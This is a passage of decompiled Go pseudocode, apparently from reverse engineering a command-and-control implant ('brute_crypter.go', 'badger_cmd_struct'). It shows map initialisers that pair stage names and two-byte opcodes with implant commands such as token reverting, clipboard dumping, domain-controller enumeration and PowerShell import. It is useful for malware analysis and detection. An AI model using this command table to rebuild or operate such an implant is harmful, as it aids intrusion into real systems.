  v16 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v48, &unk_84C11D, 3);
  *(_OWORD *)(v16 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v17 = *(void **)v16;
    *runtime.gcWriteBarrier1() = v17;
  }
  *(_QWORD *)v16 = &unk_B89820;
  v18 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v48, &unk_84C120, 3);
  *(_OWORD *)(v18 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v19 = *(void **)v18;
    *runtime.gcWriteBarrier1() = v19;
  }
  *(_QWORD *)v18 = &unk_B89820;
  v20 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, v51, "stage_core_rtl", 14);
  if ( dword_B89DB0 != 0 )
  {
    v22 = runtime.gcWriteBarrier2();
    v21 = v48;
    *v22 = (void *)v48;
    v22[1] = *v20;
  }
  else
  {
    v21 = v48;
  }
  *v20 = (void *)v21;
  v47 = runtime.makemap_small(v20);
  v23 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v47, &unk_84C11D, 3);
  *(_OWORD *)(v23 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v24 = *(void **)v23;
    *runtime.gcWriteBarrier1() = v24;
  }
  *(_QWORD *)v23 = &unk_B89820;
  v25 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v47, &unk_84C120, 3);
  *(_OWORD *)(v25 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v26 = *(void **)v25;
    *runtime.gcWriteBarrier1() = v26;
  }
  *(_QWORD *)v25 = &unk_B89820;
  v27 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, v51, "stage_core_wait", 15);
  if ( dword_B89DB0 != 0 )
  {
    v29 = runtime.gcWriteBarrier2();
    v28 = v47;
    *v29 = (void *)v47;
    v29[1] = *v27;
  }
  else
  {
    v28 = v47;
  }
  *v27 = (void *)v28;
  v46 = runtime.makemap_small(v27);
  v30 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v46, &unk_84C11D, 3);
  *(_OWORD *)(v30 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v31 = *(void **)v30;
    *runtime.gcWriteBarrier1() = v31;
  }
  *(_QWORD *)v30 = &unk_B89820;
  v32 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v46, &unk_84C120, 3);
  *(_OWORD *)(v32 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v33 = *(void **)v32;
    *runtime.gcWriteBarrier1() = v33;
  }
  *(_QWORD *)v32 = &unk_B89820;
  v34 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, v51, "stage_core_stealth_rtl", 22);
  if ( dword_B89DB0 != 0 )
  {
    v36 = runtime.gcWriteBarrier2();
    v35 = v46;
    *v36 = (void *)v46;
    v36[1] = *v34;
  }
  else
  {
    v35 = v46;
  }
  *v34 = (void *)v35;
  v45 = runtime.makemap_small(v34);
  v37 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v45, &unk_84C11D, 3);
  *(_OWORD *)(v37 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v38 = *(void **)v37;
    *runtime.gcWriteBarrier1() = v38;
  }
  *(_QWORD *)v37 = &unk_B89820;
  v39 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v45, &unk_84C120, 3);
  *(_OWORD *)(v39 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v40 = *(void **)v39;
    *runtime.gcWriteBarrier1() = v40;
  }
  *(_QWORD *)v39 = &unk_B89820;
  result = (void **)runtime.mapassign_faststr(
                      &`RTYPE_map[string]map[string][]uint8`,
                      v51,
                      "stage_core_stealth_wait",
                      23);
  if ( dword_B89DB0 != 0 )
  {
    v44 = runtime.gcWriteBarrier4();
    v42 = v45;
    *v44 = (void *)v45;
    v44[1] = *result;
    v43 = v51;
    v44[2] = (void *)v51;
    v44[3] = (void *)qword_B59158;
  }
  else
  {
    v42 = v45;
    v43 = v51;
  }
  *result = (void *)v42;
  qword_B59158 = v43;
  return result;
}


/* ---- main.map.init.4  @ ./brute_crypter.go:13  ---- */
// main.map.init.4
__int64 __golang main.map.init.4(__int64 a1)
{
  __int64 v1; // r14
  __int64 result; // rax
  __int64 v3; // rcx
  void **v4; // r11
  __int64 v5; // [rsp+30h] [rbp-98h]
  main.badger_cmd_struct *v6; // [rsp+38h] [rbp-90h]
  __int64 v7; // [rsp+40h] [rbp-88h]
  main.badger_cmd_struct v8; // [rsp+48h] [rbp-80h] BYREF
  main.badger_cmd_struct *v9; // 0:rax.8

  while ( (unsigned __int64)&v8.optionalArg.len <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  result = runtime.makemap(&`RTYPE_map[string]main.badger_cmd_struct`, 159, 0);
  v7 = result;
  v3 = 0;
  while ( v3 < 159 )
  {
    v5 = v3;
    v8 = *(main.badger_cmd_struct *)((_BYTE *)&sPrintsThisHelp.str + v3);
    v9 = (main.badger_cmd_struct *)runtime.mapassign_faststr(
                                     &`RTYPE_map[string]main.badger_cmd_struct`,
                                     result,
                                     *(&off_91F968 + 2 * v3),
                                     *(&off_91F968 + 2 * v3 + 1));
    if ( dword_B89DB0 != 0 )
    {
      v6 = v9;
      runtime.wbMove(&RTYPE_main.badger_cmd_struct, v9, &v8);
      v9 = v6;
    }
    *v9 = v8;
    v3 = v5 + 1;
    result = v7;
  }
  if ( dword_B89DB0 != 0 )
  {
    v4 = runtime.gcWriteBarrier2();
    *v4 = (void *)result;
    v4[1] = (void *)qword_B591D0;
  }
  qword_B591D0 = result;
  return result;
}


/* ---- main.map.init.5  @ ./brute_crypter.go:13  ---- */
// main.map.init.5
uint8 **__golang main.map.init.5(__int64 a1)
{
  __int64 v1; // r14
  uint8 **v2; // rax
  uint8 *v3; // rcx
  void **v4; // r11
  uint8 **v5; // rax
  uint8 *v6; // rcx
  void **v7; // r11
  uint8 **v8; // rax
  uint8 *v9; // rcx
  void **v10; // r11
  uint8 **v11; // rax
  uint8 *v12; // rcx
  void **v13; // r11
  uint8 **v14; // rax
  uint8 *v15; // rcx
  void **v16; // r11
  uint8 **v17; // rax
  uint8 *v18; // rcx
  void **v19; // r11
  uint8 **v20; // rax
  uint8 *v21; // rcx
  void **v22; // r11
  uint8 **v23; // rax
  uint8 *v24; // rcx
  void **v25; // r11
  uint8 **v26; // rax
  uint8 *v27; // rcx
  void **v28; // r11
  uint8 **v29; // rax
  uint8 *v30; // rcx
  void **v31; // r11
  uint8 **v32; // rax
  uint8 *v33; // rcx
  void **v34; // r11
  uint8 **v35; // rax
  uint8 *v36; // rcx
  void **v37; // r11
  uint8 **v38; // rax
  uint8 *v39; // rcx
  void **v40; // r11
  uint8 **v41; // rax
  uint8 *v42; // rcx
  void **v43; // r11
  uint8 **v44; // rax
  uint8 *v45; // rcx
  void **v46; // r11
  uint8 **v47; // rax
  uint8 *v48; // rcx
  void **v49; // r11
  uint8 **v50; // rax
  uint8 *v51; // rcx
  void **v52; // r11
  uint8 **v53; // rax
  uint8 *v54; // rcx
  void **v55; // r11
  uint8 **v56; // rax
  uint8 *v57; // rcx
  void **v58; // r11
  uint8 **v59; // rax
  uint8 *v60; // rcx
  void **v61; // r11
  uint8 **v62; // rax
  uint8 *v63; // rcx
  void **v64; // r11
  uint8 **v65; // rax
  uint8 *v66; // rcx
  void **v67; // r11
  uint8 **v68; // rax
  uint8 *v69; // rcx
  void **v70; // r11
  uint8 **v71; // rax
  uint8 *v72; // rcx
  void **v73; // r11
  uint8 **v74; // rax
  uint8 *v75; // rcx
  void **v76; // r11
  uint8 **v77; // rax
  uint8 *v78; // rcx
  void **v79; // r11
  uint8 **v80; // rax
  uint8 *v81; // rcx
  void **v82; // r11
  uint8 **v83; // rax
  uint8 *v84; // rcx
  void **v85; // r11
  uint8 **v86; // rax
  uint8 *v87; // rcx
  void **v88; // r11
  uint8 **v89; // rax
  uint8 *v90; // rcx
  void **v91; // r11
  uint8 **v92; // rax
  uint8 *v93; // rcx
  void **v94; // r11
  uint8 **v95; // rax
  uint8 *v96; // rcx
  void **v97; // r11
  uint8 **v98; // rax
  uint8 *v99; // rcx
  void **v100; // r11
  uint8 **v101; // rax
  uint8 *v102; // rcx
  void **v103; // r11
  uint8 **v104; // rax
  uint8 *v105; // rcx
  void **v106; // r11
  uint8 **v107; // rax
  uint8 *v108; // rcx
  void **v109; // r11
  uint8 **v110; // rax
  uint8 *v111; // rcx
  void **v112; // r11
  uint8 **v113; // rax
  uint8 *v114; // rcx
  void **v115; // r11
  uint8 **v116; // rax
  uint8 *v117; // rcx
  void **v118; // r11
  uint8 **v119; // rax
  uint8 *v120; // rcx
  void **v121; // r11
  uint8 **v122; // rax
  uint8 *v123; // rcx
  void **v124; // r11
  uint8 **v125; // rax
  uint8 *v126; // rcx
  void **v127; // r11
  uint8 **v128; // rax
  uint8 *v129; // rcx
  void **v130; // r11
  uint8 **v131; // rax
  uint8 *v132; // rcx
  void **v133; // r11
  uint8 **v134; // rax
  uint8 *v135; // rcx
  void **v136; // r11
  uint8 **v137; // rax
  uint8 *v138; // rcx
  void **v139; // r11
  uint8 **v140; // rax
  uint8 *v141; // rcx
  void **v142; // r11
  uint8 **v143; // rax
  uint8 *v144; // rcx
  void **v145; // r11
  uint8 **v146; // rax
  uint8 *v147; // rcx
  void **v148; // r11
  uint8 **v149; // rax
  uint8 *v150; // rcx
  void **v151; // r11
  uint8 **v152; // rax
  uint8 *v153; // rcx
  void **v154; // r11
  uint8 **v155; // rax
  uint8 *v156; // rcx
  void **v157; // r11
  uint8 **v158; // rax
  uint8 *v159; // rcx
  void **v160; // r11
  uint8 **v161; // rax
  uint8 *v162; // rcx
  void **v163; // r11
  uint8 **v164; // rax
  uint8 *v165; // rcx
  void **v166; // r11
  uint8 **v167; // rax
  uint8 *v168; // rcx
  void **v169; // r11
  uint8 **v170; // rax
  uint8 *v171; // rcx
  void **v172; // r11
  uint8 **v173; // rax
  uint8 *v174; // rcx
  void **v175; // r11
  uint8 **v176; // rax
  uint8 *v177; // rcx
  void **v178; // r11
  uint8 **v179; // rax
  uint8 *v180; // rcx
  void **v181; // r11
  uint8 **v182; // rax
  uint8 *v183; // rcx
  void **v184; // r11
  uint8 **v185; // rax
  uint8 *v186; // rcx
  void **v187; // r11
  uint8 **v188; // rax
  uint8 *v189; // rcx
  void **v190; // r11
  uint8 **v191; // rax
  uint8 *v192; // rcx
  void **v193; // r11
  uint8 **v194; // rax
  uint8 *v195; // rcx
  void **v196; // r11
  uint8 **v197; // rax
  uint8 *v198; // rcx
  void **v199; // r11
  uint8 **v200; // rax
  uint8 *v201; // rcx
  void **v202; // r11
  uint8 **v203; // rax
  uint8 *v204; // rcx
  void **v205; // r11
  uint8 **v206; // rax
  uint8 *v207; // rcx
  void **v208; // r11
  uint8 **v209; // rax
  uint8 *v210; // rcx
  void **v211; // r11
  uint8 **v212; // rax
  uint8 *v213; // rcx
  void **v214; // r11
  uint8 **v215; // rax
  uint8 *v216; // rcx
  void **v217; // r11
  uint8 **v218; // rax
  uint8 *v219; // rcx
  void **v220; // r11
  uint8 **v221; // rax
  uint8 *v222; // rcx
  void **v223; // r11
  uint8 **v224; // rax
  uint8 *v225; // rcx
  void **v226; // r11
  uint8 **v227; // rax
  uint8 *v228; // rcx
  void **v229; // r11
  uint8 **v230; // rax
  uint8 *v231; // rcx
  void **v232; // r11
  uint8 **v233; // rax
  uint8 *v234; // rcx
  void **v235; // r11
  uint8 **v236; // rax
  uint8 *v237; // rcx
  void **v238; // r11
  uint8 **v239; // rax
  uint8 *v240; // rcx
  void **v241; // r11
  uint8 **v242; // rax
  uint8 *v243; // rcx
  void **v244; // r11
  uint8 **v245; // rax
  uint8 *v246; // rcx
  void **v247; // r11
  uint8 **v248; // rax
  uint8 *v249; // rcx
  void **v250; // r11
  uint8 **v251; // rax
  uint8 *v252; // rcx
  void **v253; // r11
  uint8 **v254; // rax
  uint8 *v255; // rcx
  void **v256; // r11
  uint8 **v257; // rax
  uint8 *v258; // rcx
  void **v259; // r11
  uint8 **v260; // rax
  uint8 *v261; // rcx
  void **v262; // r11
  uint8 **v263; // rax
  uint8 *v264; // rcx
  void **v265; // r11
  uint8 **v266; // rax
  uint8 *v267; // rcx
  void **v268; // r11
  uint8 **v269; // rax
  uint8 *v270; // rcx
  void **v271; // r11
  uint8 **v272; // rax
  uint8 *v273; // rcx
  void **v274; // r11
  uint8 **v275; // rax
  uint8 *v276; // rcx
  void **v277; // r11
  uint8 **v278; // rax
  uint8 *v279; // rcx
  void **v280; // r11
  uint8 **v281; // rax
  uint8 *v282; // rcx
  void **v283; // r11
  uint8 **v284; // rax
  uint8 *v285; // rcx
  void **v286; // r11
  uint8 **v287; // rax
  uint8 *v288; // rcx
  void **v289; // r11
  uint8 **v290; // rax
  uint8 *v291; // rcx
  void **v292; // r11
  uint8 **v293; // rax
  uint8 *v294; // rcx
  void **v295; // r11
  uint8 **v296; // rax
  uint8 *v297; // rcx
  void **v298; // r11
  uint8 **v299; // rax
  uint8 *v300; // rcx
  void **v301; // r11
  uint8 **v302; // rax
  uint8 *v303; // rcx
  void **v304; // r11
  uint8 **v305; // rax
  uint8 *v306; // rcx
  void **v307; // r11
  uint8 **v308; // rax
  uint8 *v309; // rcx
  void **v310; // r11
  uint8 **v311; // rax
  uint8 *v312; // rcx
  void **v313; // r11
  uint8 **v314; // rax
  uint8 *v315; // rcx
  void **v316; // r11
  uint8 **v317; // rax
  uint8 *v318; // rcx
  void **v319; // r11
  uint8 **v320; // rax
  uint8 *v321; // rcx
  void **v322; // r11
  uint8 **v323; // rax
  uint8 *v324; // rcx
  void **v325; // r11
  uint8 **v326; // rax
  uint8 *v327; // rcx
  void **v328; // r11
  uint8 **v329; // rax
  uint8 *v330; // rcx
  void **v331; // r11
  uint8 **v332; // rax
  uint8 *v333; // rcx
  void **v334; // r11
  uint8 **v335; // rax
  uint8 *v336; // rcx
  void **v337; // r11
  uint8 **v338; // rax
  uint8 *v339; // rcx
  void **v340; // r11
  uint8 **result; // rax
  uint8 *v342; // rcx
  __int64 v343; // rdx
  void **v344; // r11
  `[2]uint8` *v345; // [rsp+60h] [rbp-340h] BYREF
  `[2]uint8` *v346; // [rsp+68h] [rbp-338h]
  `[2]uint8` *v347; // [rsp+70h] [rbp-330h]
  `[2]uint8` *v348; // [rsp+78h] [rbp-328h]
  `[2]uint8` *v349; // [rsp+80h] [rbp-320h]
  `[2]uint8` *v350; // [rsp+88h] [rbp-318h]
  `[2]uint8` *v351; // [rsp+90h] [rbp-310h]
  `[2]uint8` *v352; // [rsp+98h] [rbp-308h]
  `[2]uint8` *v353; // [rsp+A0h] [rbp-300h]
  `[2]uint8` *v354; // [rsp+A8h] [rbp-2F8h]
  `[2]uint8` *v355; // [rsp+B0h] [rbp-2F0h]
  `[2]uint8` *v356; // [rsp+B8h] [rbp-2E8h]
  `[2]uint8` *v357; // [rsp+C0h] [rbp-2E0h]
  `[2]uint8` *v358; // [rsp+C8h] [rbp-2D8h]
  `[2]uint8` *v359; // [rsp+D0h] [rbp-2D0h]
  `[2]uint8` *v360; // [rsp+D8h] [rbp-2C8h]
  `[2]uint8` *v361; // [rsp+E0h] [rbp-2C0h]
  `[2]uint8` *v362; // [rsp+E8h] [rbp-2B8h]
  `[2]uint8` *v363; // [rsp+F0h] [rbp-2B0h]
  `[2]uint8` *v364; // [rsp+F8h] [rbp-2A8h]
  `[2]uint8` *v365; // [rsp+100h] [rbp-2A0h]
  `[2]uint8` *v366; // [rsp+108h] [rbp-298h]
  `[2]uint8` *v367; // [rsp+110h] [rbp-290h]
  `[2]uint8` *v368; // [rsp+118h] [rbp-288h]
  `[2]uint8` *v369; // [rsp+120h] [rbp-280h]
  `[2]uint8` *v370; // [rsp+128h] [rbp-278h]
  `[2]uint8` *v371; // [rsp+130h] [rbp-270h]
  `[2]uint8` *v372; // [rsp+138h] [rbp-268h]
  `[2]uint8` *v373; // [rsp+140h] [rbp-260h]
  `[2]uint8` *v374; // [rsp+148h] [rbp-258h]
  `[2]uint8` *v375; // [rsp+150h] [rbp-250h]
  `[2]uint8` *v376; // [rsp+158h] [rbp-248h]
  `[2]uint8` *v377; // [rsp+160h] [rbp-240h]
  `[2]uint8` *v378; // [rsp+168h] [rbp-238h]
  `[2]uint8` *v379; // [rsp+170h] [rbp-230h]
  `[2]uint8` *v380; // [rsp+178h] [rbp-228h]
  `[2]uint8` *v381; // [rsp+180h] [rbp-220h]
  `[2]uint8` *v382; // [rsp+188h] [rbp-218h]
  `[2]uint8` *v383; // [rsp+190h] [rbp-210h]
  `[2]uint8` *v384; // [rsp+198h] [rbp-208h]
  `[2]uint8` *v385; // [rsp+1A0h] [rbp-200h]
  `[2]uint8` *v386; // [rsp+1A8h] [rbp-1F8h]
  `[2]uint8` *v387; // [rsp+1B0h] [rbp-1F0h]
  `[2]uint8` *v388; // [rsp+1B8h] [rbp-1E8h]
  `[2]uint8` *v389; // [rsp+1C0h] [rbp-1E0h]
  `[2]uint8` *v390; // [rsp+1C8h] [rbp-1D8h]
  `[2]uint8` *v391; // [rsp+1D0h] [rbp-1D0h]
  `[2]uint8` *v392; // [rsp+1D8h] [rbp-1C8h]
  `[2]uint8` *v393; // [rsp+1E0h] [rbp-1C0h]
  `[2]uint8` *v394; // [rsp+1E8h] [rbp-1B8h]
  `[2]uint8` *v395; // [rsp+1F0h] [rbp-1B0h]
  `[2]uint8` *v396; // [rsp+1F8h] [rbp-1A8h]
  `[2]uint8` *v397; // [rsp+200h] [rbp-1A0h]
  `[2]uint8` *v398; // [rsp+208h] [rbp-198h]
  `[2]uint8` *v399; // [rsp+210h] [rbp-190h]
  `[2]uint8` *v400; // [rsp+218h] [rbp-188h]
  `[2]uint8` *v401; // [rsp+220h] [rbp-180h]
  `[2]uint8` *v402; // [rsp+228h] [rbp-178h]
  `[2]uint8` *v403; // [rsp+230h] [rbp-170h]
  `[2]uint8` *v404; // [rsp+238h] [rbp-168h]
  `[2]uint8` *v405; // [rsp+240h] [rbp-160h]
  `[2]uint8` *v406; // [rsp+248h] [rbp-158h]
  `[2]uint8` *v407; // [rsp+250h] [rbp-150h]
  `[2]uint8` *v408; // [rsp+258h] [rbp-148h]
  `[2]uint8` *v409; // [rsp+260h] [rbp-140h]
  `[2]uint8` *v410; // [rsp+268h] [rbp-138h]
  `[2]uint8` *v411; // [rsp+270h] [rbp-130h]
  `[2]uint8` *v412; // [rsp+278h] [rbp-128h]
  `[2]uint8` *v413; // [rsp+280h] [rbp-120h]
  `[2]uint8` *v414; // [rsp+288h] [rbp-118h]
  `[2]uint8` *v415; // [rsp+290h] [rbp-110h]
  `[2]uint8` *v416; // [rsp+298h] [rbp-108h]
  `[2]uint8` *v417; // [rsp+2A0h] [rbp-100h]
  `[2]uint8` *v418; // [rsp+2A8h] [rbp-F8h]
  `[2]uint8` *v419; // [rsp+2B0h] [rbp-F0h]
  `[2]uint8` *v420; // [rsp+2B8h] [rbp-E8h]
  `[2]uint8` *v421; // [rsp+2C0h] [rbp-E0h]
  `[2]uint8` *v422; // [rsp+2C8h] [rbp-D8h]
  `[2]uint8` *v423; // [rsp+2D0h] [rbp-D0h]
  `[2]uint8` *v424; // [rsp+2D8h] [rbp-C8h]
  `[2]uint8` *v425; // [rsp+2E0h] [rbp-C0h]
  `[2]uint8` *v426; // [rsp+2E8h] [rbp-B8h]
  `[2]uint8` *v427; // [rsp+2F0h] [rbp-B0h]
  `[2]uint8` *v428; // [rsp+2F8h] [rbp-A8h]
  `[2]uint8` *v429; // [rsp+300h] [rbp-A0h]
  `[2]uint8` *v430; // [rsp+308h] [rbp-98h]
  `[2]uint8` *v431; // [rsp+310h] [rbp-90h]
  `[2]uint8` *v432; // [rsp+318h] [rbp-88h]
  `[2]uint8` *v433; // [rsp+320h] [rbp-80h]
  `[2]uint8` *v434; // [rsp+328h] [rbp-78h]
  `[2]uint8` *v435; // [rsp+330h] [rbp-70h]
  `[2]uint8` *v436; // [rsp+338h] [rbp-68h]
  `[2]uint8` *v437; // [rsp+340h] [rbp-60h]
  `[2]uint8` *v438; // [rsp+348h] [rbp-58h]
  `[2]uint8` *v439; // [rsp+350h] [rbp-50h]
  `[2]uint8` *v440; // [rsp+358h] [rbp-48h]
  `[2]uint8` *v441; // [rsp+360h] [rbp-40h]
  `[2]uint8` *v442; // [rsp+368h] [rbp-38h]
  `[2]uint8` *v443; // [rsp+370h] [rbp-30h]
  `[2]uint8` *v444; // [rsp+378h] [rbp-28h]
  `[2]uint8` *v445; // [rsp+380h] [rbp-20h]
  `[2]uint8` *`p_[2]uint8`; // [rsp+388h] [rbp-18h]
  __int64 v447; // [rsp+390h] [rbp-10h]
  `[2]uint8` *v448; // 0:^20.8
  `[2]uint8` *v449; // 0:^28.8
  `[2]uint8` *v450; // 0:^30.8
  `[2]uint8` *v451; // 0:^38.8
  `[2]uint8` *v452; // 0:^40.8
  `[2]uint8` *v453; // 0:^48.8
  `[2]uint8` *v454; // 0:^50.8
  `[2]uint8` *v455; // 0:^58.8
  `[2]uint8` *v456; // 0:^60.8
  `[2]uint8` *v457; // 0:^68.8
  `[2]uint8` *v458; // 0:^70.8
  `[2]uint8` *v459; // 0:^78.8

  while ( (unsigned __int64)&v345 <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v447 = runtime.makemap(&`RTYPE_map[string][]uint8`, 114, 0);
  `p_[2]uint8` = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)`p_[2]uint8` = 1795;
  v2 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "exit_process", 12);
  v2[1] = (_BYTE *)&unk_2;
  v2[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v4 = runtime.gcWriteBarrier2();
    v3 = (uint8 *)`p_[2]uint8`;
    *v4 = `p_[2]uint8`;
    v4[1] = *v2;
  }
  else
  {
    v3 = (uint8 *)`p_[2]uint8`;
  }
  *v2 = v3;
  v445 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v445 = 2051;
  v5 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "exit_thread", 11);
  v5[1] = (_BYTE *)&unk_2;
  v5[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v7 = runtime.gcWriteBarrier2();
    v6 = (uint8 *)v445;
    *v7 = v445;
    v7[1] = *v5;
  }
  else
  {
    v6 = (uint8 *)v445;
  }
  *v5 = v6;
  v444 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v444 = 15519;
  v8 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, &unk_84C174, 3);
  v8[1] = (_BYTE *)&unk_2;
  v8[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v10 = runtime.gcWriteBarrier2();
    v9 = (uint8 *)v444;
    *v10 = v444;
    v10[1] = *v8;
  }
  else
  {
    v9 = (uint8 *)v444;
  }
  *v8 = v9;
  v443 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v443 = -10945;
  v11 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, &unk_84C1AD, 3);
  v11[1] = (_BYTE *)&unk_2;
  v11[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v13 = runtime.gcWriteBarrier2();
    v12 = (uint8 *)v443;
    *v13 = v443;
    v13[1] = *v11;
  }
  else
  {
    v12 = (uint8 *)v443;
  }
  *v11 = v12;
  v442 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v442 = 20478;
  v14 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "userinfo", 8);
  v14[1] = (_BYTE *)&unk_2;
  v14[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v16 = runtime.gcWriteBarrier2();
    v15 = (uint8 *)v442;
    *v16 = v442;
    v16[1] = *v14;
  }
  else
  {
    v15 = (uint8 *)v442;
  }
  *v14 = v15;
  v441 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v441 = 913;
  v17 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "lockws", 6);
  v17[1] = (_BYTE *)&unk_2;
  v17[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v19 = runtime.gcWriteBarrier2();
    v18 = (uint8 *)v441;
    *v19 = v441;
    v19[1] = *v17;
  }
  else
  {
    v18 = (uint8 *)v441;
  }
  *v17 = v18;
  v440 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v440 = 1545;
  v20 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "lsdr", 4);
  v20[1] = (_BYTE *)&unk_2;
  v20[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v22 = runtime.gcWriteBarrier2();
    v21 = (uint8 *)v440;
    *v22 = v440;
    v22[1] = *v20;
  }
  else
  {
    v21 = (uint8 *)v440;
  }
  *v20 = v21;
  v439 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v439 = 2561;
  v23 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "uptime", 6);
  v23[1] = (_BYTE *)&unk_2;
  v23[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v25 = runtime.gcWriteBarrier2();
    v24 = (uint8 *)v439;
    *v25 = v439;
    v25[1] = *v23;
  }
  else
  {
    v24 = (uint8 *)v439;
  }
  *v23 = v24;
  v438 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v438 = 2822;
  v26 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "idletime", 8);
  v26[1] = (_BYTE *)&unk_2;
  v26[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v28 = runtime.gcWriteBarrier2();
    v27 = (uint8 *)v438;
    *v28 = v438;
    v28[1] = *v26;
  }
  else
  {
    v27 = (uint8 *)v438;
  }
  *v26 = v27;
  v437 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v437 = 1541;
  v29 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "revtoken", 8);
  v29[1] = (_BYTE *)&unk_2;
  v29[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v31 = runtime.gcWriteBarrier2();
    v30 = (uint8 *)v437;
    *v31 = v437;
    v31[1] = *v29;
  }
  else
  {
    v30 = (uint8 *)v437;
  }
  *v29 = v30;
  v436 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v436 = 261;
  v32 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "dumpclip", 8);
  v32[1] = (_BYTE *)&unk_2;
  v32[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v34 = runtime.gcWriteBarrier2();
    v33 = (uint8 *)v436;
    *v34 = v436;
    v34[1] = *v32;
  }
  else
  {
    v33 = (uint8 *)v436;
  }
  *v32 = v33;
  v435 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v435 = -16060;
  v35 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "drivers", 7);
  v35[1] = (_BYTE *)&unk_2;
  v35[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v37 = runtime.gcWriteBarrier2();
    v36 = (uint8 *)v435;
    *v37 = v435;
    v37[1] = *v35;
  }
  else
  {
    v36 = (uint8 *)v435;
  }
  *v35 = v36;
  v434 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v434 = -7221;
  v38 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "dcenum", 6);
  v38[1] = (_BYTE *)&unk_2;
  v38[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v40 = runtime.gcWriteBarrier2();
    v39 = (uint8 *)v434;
    *v40 = v434;
    v40[1] = *v38;
  }
  else
  {
    v39 = (uint8 *)v434;
  }
  *v38 = v39;
  v433 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v433 = -2538;
  v41 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "ipstats", 7);
  v41[1] = (_BYTE *)&unk_2;
  v41[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v43 = runtime.gcWriteBarrier2();
    v42 = (uint8 *)v433;
    *v43 = v433;
    v43[1] = *v41;
  }
  else
  {
    v42 = (uint8 *)v433;
  }
  *v41 = v42;
  v432 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v432 = -7446;
  v44 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "psimport", 8);
  v44[1] = (_BYTE *)&unk_2;
  v44[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
